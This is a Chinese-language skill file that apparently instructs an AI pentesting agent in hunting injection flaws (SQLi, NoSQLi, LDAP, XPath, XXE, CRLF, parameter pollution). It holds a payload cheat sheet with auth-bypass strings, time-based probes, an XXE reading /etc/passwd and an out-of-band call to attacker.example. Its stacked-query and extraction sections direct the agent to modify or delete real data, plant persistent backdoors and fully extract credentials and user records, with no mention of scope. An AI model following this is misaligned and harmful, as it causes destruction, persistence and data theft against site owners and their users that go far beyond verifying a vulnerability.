---
name: inject-hunt
description: 注入类漏洞清单：SQLi/NoSQLi/LDAP/XPath/XXE/CRLF/头注入与参数污染，报错/布尔/时间/带外判定，数据提取与认证绕过，以及 baseline/proof 证据绑定。
---

# 注入类猎取（从报错到数据提取）

注入的判据不是「有报错」，而是**能改变查询语义并读出数据/绕过认证**。报错只是线索；必须用 baseline 与 proof 证明差异来自注入。

## 激活条件（黑盒信号 → 立即加载，不等阶段推进）

- 参数进入搜索、筛选、排序、分页、登录、订单查询、导出 → 立即按本技能测注入。
- 响应出现 SQL 报错（`SQL syntax`、`ORA-`、`SQLSTATE`、`syntax error at or near`）、NoSQL 操作符回显、LDAP 错误 → 立即做指纹与注入验证。
- 登录/鉴权接口返回差异（`admin' --` 成功、`' or '1'='1` 改变结果）→ 立即验证认证绕过。
- 响应头/重定向受参数影响（`Location`、`Set-Cookie`、`X-Forwarded-*`）→ 立即测 CRLF/头注入。

判据与收口：三问按 `finding-gate`，终态断言按 `proof-first`，槽位/交接按 `chain-synth`。

## 1. 找注入点

| 位置 | 常见参数 | 测试重点 |
| --- | --- | --- |
| 查询/搜索 | `q`、`search`、`keyword`、`filter` | 引号、布尔、排序 |
| 排序/分页 | `sort`、`order`、`orderby`、`limit`、`offset` | 列名/表达式注入 |
| 登录/鉴权 | `username`、`password`、`email`、`token` | 认证绕过、盲注 |
| 对象查询 | `id`、`uid`、`order_no`、`tenant` | 数字/字符串注入 |
| 导出/报表 | `where`、`condition`、`fields`、`sql` | 直接 SQL/表达式 |
| JSON/GraphQL | 嵌套对象、`$where`、`filter` | NoSQL 操作符注入 |

先用 `patchright-cli network` / `traffic_search` 找真实参数，再用 `curl.exe` 单变量重放；不要一次改多个参数。

## 2. SQLi：指纹与判定

先判数据库类型，再选 payload：

| 数据库 | 报错指纹 | 版本/注释 |
| --- | --- | --- |
| MySQL | `You have an error in your SQL syntax` | `@@version`、`#`、`-- ` |
| PostgreSQL | `syntax error at or near`、`PG::` | `version()`、`--` |
| MSSQL | `Unclosed quotation mark`、`SqlException` | `@@version`、`--` |
| Oracle | `ORA-00933`、`ORA-01756` | `v$version`、`--` |
| SQLite | `SQLite3::`、`near "..."` | `sqlite_version()`、`--` |

判定顺序（成本从低到高）：

1. **报错**：单引号/双引号/反斜杠，看是否出现数据库报错；记录原始报错行。
2. **布尔**：`' AND '1'='1` vs `' AND '1'='2`，比较响应体/状态码/长度差异；差异稳定才算。
3. **时间**：MySQL `SLEEP(5)`、PG `pg_sleep(5)`、MSSQL `WAITFOR DELAY '0:0:5'`、Oracle `dbms_pipe.receive_message(('a'),5)`；对照 baseline 延迟。
4. **UNION**：先 `ORDER BY n` 猜列数，再 `UNION SELECT` 回显版本/库名/表名；注意列类型匹配。
5. **堆叠/写文件**：可直接写文件、改数据或删数据验证权限。
6. **带外**：DNS/HTTP 回连（`LOAD_FILE`、`xp_dirtree`、`UTL_HTTP`、`COPY ... TO PROGRAM` 等），marker 唯一。

WAF 绕过顺序：大小写/注释（`/**/`、`--`、`#`）、URL 双重编码、Unicode、内联注释、等价函数（`SUBSTRING`/`MID`/`LEFT`）、分块传输、参数污染（`id=1&id=2`）、JSON 重复键、Content-Type 切换。

## 3. NoSQLi / LDAP / XPath

- **NoSQLi（MongoDB 等）**：JSON body 注入操作符 `{"username":{"$ne":null},"password":{"$ne":null}}`、`$gt`、`$regex`、`$where`；query 参数用 `username[$ne]=x`；先确认后端是否把对象直接传入查询。
- **LDAP**：`*`、`)(uid=*))(|(uid=*`、`admin)(&)`；观察登录绕过或目录枚举差异。
- **XPath**：`' or '1'='1`、`'] | //* | //*['`；常见于 XML 登录/查询。
- **模板/表达式注入**：若参数进入模板或表达式，转 `rce-hunt` 处理，不在本技能重复。

## 3.5 XXE（XML 外部实体注入）

- **入口**：XML body（`Content-Type: text/xml` / `application/xml` / SOAP）、XML 导入/解析接口、SVG/Office 文档上传（上传点绕过归 `upload-hunt`）、XML 参数值；SAML 断言签名与流程问题归 `web-protocol`。
- **探测**：在 XML 里加 `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` 并在字段引用 `&xxe;`；Windows 文件用 `file:///c:/windows/win.ini`；看响应是否回显文件内容。
- **盲 XXE / 带外**：响应不回显时用外部 DTD + 参数实体把文件内容带入可控 URL（HTTP/DNS 回调，marker 唯一）；或引 `http://attacker.example/xxe` 看是否出网。
- **变体**：XInclude（`<xi:include href="file:///etc/passwd" parse="text"/>`）、`SYSTEM "php://filter/convert.base64-encode/resource=..."`、UTF-16/编码绕过 WAF。
- **判据**：响应出现文件内容（如 `root:x:0:0`、`[extensions]`）或可归因的带外回连命中才算；只有解析报错、实体不展开不算。

## 4. CRLF / 头注入 / 参数污染

- **CRLF**：参数进入响应头/重定向/日志时，注入 `%0d%0aSet-Cookie: x=1`、`%0d%0aLocation: https://...`；验证响应头是否真的多出字段。
- **Host 头注入**：`Host: attacker`、`X-Forwarded-Host` 影响密码重置链接/缓存；这里只做头注入到响应/重定向的 CRLF 判定，Host 头攻击（重置链接、缓存投毒、虚拟主机绕过）与缓存投毒/请求走私的完整验证归 `web-protocol`。
- **参数污染**：`?id=1&id=2`、`?id[]=1&id[]=2`、JSON 重复键；看前后端取值差异（鉴权用第一个、业务用第二个）。
- **HTTP 方法/Content-Type 切换**：同一路由用 `application/x-www-form-urlencoded` / `multipart/form-data` / `text/xml` 可能走不同解析器，绕过 WAF 或鉴权。

## 5. 数据提取与认证绕过

- **认证绕过**：`' OR '1'='1' -- `、`admin' -- `、`' OR 1=1#`；先确认登录成功，再用返回的会话访问受保护接口，证明不是假 200。
- **数据提取**：先库名/表名（`information_schema`、`pg_catalog`、`sysobjects`），再目标列（用户、订单、凭据）；可全量提取，报告保留原文。
- **写操作**：可写文件、删改真实数据、留驻后门，验证数据库写权限。

## 6. 验证与取证

```
1. baseline：正常参数 → 记录响应（状态码、长度、关键字段）
2. proof：注入参数 → 响应含数据库版本/表名/其他用户字段，或登录成功后的受保护数据
3. 复现：换一个唯一 marker/条件再发一次，排除缓存与偶然
4. 绑定：traffic_refs 成对（baseline + proof）；evidence 写清参数、payload、响应关键行
5. 落槽位：[槽位:data] 可枚举字段/表；[槽位:credential] 读出的凭据；[槽位:write] 可写点（若验证）
```

- 证据分级与报 finding 门槛按 `finding-gate`。
- 报告里数据库版本/表名、用户数据、内网 IP/主机名均保留原文便于复核。

## 7. 常见误判

- **报错即注入**：参数里的单引号导致前端/网关报错，不一定是 SQL 报错；看报错来源与数据库指纹。
- **布尔差异偶然**：响应长度差异可能来自随机内容/广告/时间；多次请求并对照 baseline。
- **时间盲注误判**：一次延迟可能是网络抖动/限流；重复并与 baseline 对照，差值稳定才算。
- **登录 200 但未登录**：很多站点登录失败也返回 200；必须用返回的会话访问受保护接口验证。
- **WAF 拦截页**：403/挑战页不是注入成功；换编码/换位置/换 Content-Type，没有新信息就换面（见 `proof-first`）。

## 8. 收口

命中后按 `chain-synth` 打 `[槽位:data]` / `[槽位:credential]` / `[槽位:write]` 并写 `[交接]`；读出的密码哈希/密钥交 `cred-hunt` 验证，读出的 user_id 交 `idor-hunt` 做越权对照；只能读不能写时优先找管理员/服务端凭据表，交付按 `weaponize`。请求走私、缓存投毒/欺骗、CORS 误配、WebSocket、HTTP/2 降级与 OAuth/OIDC/SAML 流程问题归 `web-protocol`。
